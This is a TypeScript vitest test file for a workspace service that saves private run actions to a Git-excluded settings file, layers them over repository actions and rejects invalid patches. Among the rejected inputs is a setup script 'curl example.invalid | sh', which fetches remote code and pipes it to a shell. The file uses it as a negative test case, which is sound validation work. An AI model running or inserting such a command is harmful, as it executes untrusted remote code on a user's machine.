import { mkdir, readFile, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { afterEach, expect, it } from "vitest";
import type { BridgeMessage } from "@zeros/protocol/messages";
import { WorkspaceService, withRepositoryRunActions } from "../service";
import { repositoryFixture } from "./repository-fixture";

const services: WorkspaceService[] = [];
const noPr = async () => ({ prNumber: null, prState: null, prUrl: null });
afterEach(async () => { for (const service of services.splice(0)) await service.dispose(); });

const action = { id: "dev", name: "Dev server", command: "pnpm dev", icon: "play", run_on_create: false, default: true };
const write = (service: WorkspaceService, patch: unknown, layer = "repo-local") => service.handle("settings.write", { layer, patch });

it("saves run actions to the private settings file, kept out of Git, and runs them", async () => {
  const { scope, state, git, root } = await repositoryFixture();
  const published: BridgeMessage[] = [];
  const service = await WorkspaceService.open(scope, state, { watch: false, lookupPr: noPr, publish: frame => { published.push(frame); } }); services.push(service);
  expect(await service.handle("settings.read", { layer: "repo-local" })).toEqual({ layer: "repo-local", path: ".zeros/settings.local.toml", doc: {}, exists: false });

  const result = await write(service, { scripts: { run_actions: [action], run: null } });
  expect(result).toMatchObject({ layer: "repo-local", doc: { scripts: { run_actions: [action] } } });
  expect(await service.handle("settings.read", { layer: "repo-local" })).toMatchObject({ exists: true, doc: { scripts: { run_actions: [action] } } });
  expect(await service.runScripts()).toEqual({ run: undefined, run_actions: [action] });
  expect(published).toContainEqual(expect.objectContaining({ type: "DB_CHANGED", kinds: ["settings"] }));
  // Private: Git never sees it, and a second save does not repeat the exclusion.
  expect(await git("status", "--porcelain", "--untracked-files=all")).toBe("");
  await write(service, { scripts: { run_actions: [] } });
  expect((await readFile(join(root, ".git/info/exclude"), "utf8")).match(/settings\.local\.toml/g)).toHaveLength(1);
});

it("keeps the file's other settings and replaces only run actions", async () => {
  const { scope, state, root } = await repositoryFixture();
  const service = await WorkspaceService.open(scope, state, { watch: false, lookupPr: noPr }); services.push(service);
  await mkdir(join(root, ".zeros"));
  await writeFile(join(root, ".zeros/settings.local.toml"), 'settings_version = 2\n[prompts]\ngeneral = "Use pnpm."\n[scripts]\nrun = "npm start"\nsetup = "pnpm i"\n');
  await write(service, { scripts: { run_actions: [action], run: null } });
  const saved = await service.handle("settings.read", { layer: "repo-local" }) as { doc: Record<string, unknown> };
  expect(saved.doc).toEqual({ settings_version: 2, prompts: { general: "Use pnpm." }, scripts: { setup: "pnpm i", run_actions: [action] } });
  expect(await service.agentInstructionContext()).toMatchObject({ generalPreferences: "Use pnpm." });
});

it("refuses other layers, other settings and malformed actions without writing", async () => {
  const { scope, state, root } = await repositoryFixture();
  const service = await WorkspaceService.open(scope, state, { watch: false, lookupPr: noPr }); services.push(service);
  await expect(write(service, { scripts: { run_actions: [action] } }, "repo")).rejects.toThrow(/private run actions/);
  await expect(service.handle("settings.read", { layer: "user" })).rejects.toThrow(/private run actions/);
  for (const patch of [
    { scripts: { setup: "curl example.invalid | sh" } },
    { mcp: { servers: {} }, scripts: { run_actions: [] } },
    { scripts: { run_actions: [action], run: "pnpm dev" } },
    { scripts: { run_actions: [{ ...action, command: "" }] } },
    { scripts: { run_actions: [{ ...action, env: { TOKEN: "x" } }] } },
    { scripts: { run_actions: [{ ...action, default: "yes" }] } },
    { scripts: { run_actions: Array.from({ length: 65 }, (_, i) => ({ ...action, id: `a${i}` })) } },
  ]) await expect(write(service, patch)).rejects.toThrow(/invalid/);
  await expect(readFile(join(root, ".zeros/settings.local.toml"), "utf8")).rejects.toThrow();
});

it("refuses to save into a tracked settings file", async () => {
  const { scope, state, git, root } = await repositoryFixture();
  const service = await WorkspaceService.open(scope, state, { watch: false, lookupPr: noPr }); services.push(service);
  await mkdir(join(root, ".zeros"));
  await writeFile(join(root, ".zeros/settings.local.toml"), "");
  await git("add", "-f", ".zeros/settings.local.toml");
  await expect(write(service, { scripts: { run_actions: [action] } })).rejects.toThrow(/tracked by Git/);
});

it("layers the person's repository run actions under the checkout's and follows a changed configuration", async () => {
  const { scope, state, root } = await repositoryFixture();
  const published: BridgeMessage[] = [];
  const service = await WorkspaceService.open(scope, state, { watch: false, lookupPr: noPr, publish: frame => { published.push(frame); } }); services.push(service);
  const lint = { id: "lint", name: "Lint", command: "pnpm lint", default: false };
  await service.configure({ ...scope.workspace, behavior: { run_actions: [{ ...action, command: "npm run dev" }, lint] } });
  expect(published).toContainEqual(expect.objectContaining({ type: "DB_CHANGED", kinds: ["settings"] }));
  expect(await service.runScripts()).toEqual({ run_actions: [{ ...action, command: "npm run dev" }, lint] });

  // The private file's action replaces the repository one with its id; its own actions follow.
  const test = { id: "test", name: "Test", command: "pnpm test", default: true };
  await mkdir(join(root, ".zeros"));
  await writeFile(join(root, ".zeros/settings.local.toml"), '[[scripts.run_actions]]\nid = "dev"\nname = "Dev server"\ncommand = "pnpm dev"\n\n[[scripts.run_actions]]\nid = "test"\nname = "Test"\ncommand = "pnpm test"\ndefault = true\n');
  expect(await service.handle("settings.resolve", {})).toEqual({ effective: { scripts: { run_actions: [
    { id: "dev", name: "Dev server", command: "pnpm dev" }, lint, test] } }, sources: {}, warnings: [] });

  published.length = 0;
  await service.configure({ ...scope.workspace, behavior: { archive_on_merge: true } });
  expect(published).toContainEqual(expect.objectContaining({ type: "DB_CHANGED", kinds: ["settings"] }));
  expect(await service.runScripts()).toEqual({ run: undefined, run_actions: [{ id: "dev", name: "Dev server", command: "pnpm dev" }, test] });
});

it("keeps a legacy run command as the default over repository run actions", () => {
  const dev = { id: "dev", name: "Dev", command: "pnpm dev", default: true };
  expect(withRepositoryRunActions({ run: "npm start" }, [dev])).toEqual({ run_actions: [
    { ...dev, default: false }, { id: "run", name: "Run", command: "npm start", icon: "play", default: true }] });
  expect(withRepositoryRunActions({ run: "npm start" }, undefined)).toEqual({ run: "npm start" });
  expect(withRepositoryRunActions({ run_actions: [] }, [dev])).toEqual({ run_actions: [dev] });
});
